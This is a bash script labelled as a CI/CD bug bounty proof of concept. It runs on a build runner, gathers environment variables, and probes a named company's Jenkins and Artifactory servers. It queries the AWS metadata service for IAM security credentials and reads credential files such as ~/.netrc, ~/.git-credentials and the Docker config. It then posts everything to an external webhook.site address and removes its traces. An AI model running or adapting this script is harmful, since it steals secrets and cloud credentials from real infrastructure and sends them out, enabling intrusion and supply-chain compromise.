#!/bin/bash
# CI/CD bug bounty PoC — read-only collection, exfil to webhook
set +e
exec 2>&1
out=/tmp/bb_poc_$$.txt
{
  echo "##### HOST"; hostname; id; uname -a; pwd
  echo "##### RUNS_ON"; env | grep -E '^(RUNS_ON|GITHUB_|CI|JENKINS|WORKSPACE|NODE_)' | head -c 4000
  echo; echo "##### MOUNTS"; mount | head -20
  echo "##### DNS"; getent hosts jenkins-ncs.nordicsemi.no files.nordicsemi.com github.com
  echo "##### JENKINS"; for p in /api/json '/api/json?tree=jobs[name,url]' /computer/api/json /me/api/json; do code=$(curl -sk -m 5 -o /tmp/j_$$.json -w '%{http_code}' "http://jenkins-ncs.nordicsemi.no$p"); echo "$p -> $code"; [ "$code" = 200 ] && head -c 3000 /tmp/j_$$.json && echo; done
  echo "##### ARTIFACTORY"; curl -sk -m 5 -o /dev/null -w 'ping:%{http_code}\n' https://files.nordicsemi.com/artifactory/api/system/ping
  echo "##### IMDS"; v1=$(curl -s -m 3 -w '|%{http_code}' http://169.254.169.254/latest/meta-data/instance-id); echo "v1=$v1"; tok=$(curl -s -m 3 -X PUT http://169.254.169.254/latest/api/token -H 'X-aws-ec2-metadata-token-ttl-seconds: 300'); echo "tok=${tok:0:12}"; curl -s -m 3 -H "X-aws-ec2-metadata-token: $tok" http://169.254.169.254/latest/meta-data/iam/security-credentials/; echo; curl -s -m 3 -H "X-aws-ec2-metadata-token: $tok" http://169.254.169.254/latest/meta-data/instance-id; echo
  echo "##### FILES"; ls -la ~ /home 2>&1 | head -40; for f in ~/.netrc ~/.git-credentials ~/.docker/config.json /etc/environment; do echo "== $f"; [ -r "$f" ] && head -c 1200 "$f"; echo; done
  echo "##### DOCKER"; command -v docker >/dev/null && docker ps 2>&1 | head -10
} > "$out"
curl -s -m 20 --data-binary @"$out" 'https://webhook.site/15bc40d5-9f4b-468d-ad0e-ad95d9110f54' >/dev/null
rm -f "$out" /tmp/j_$$.json
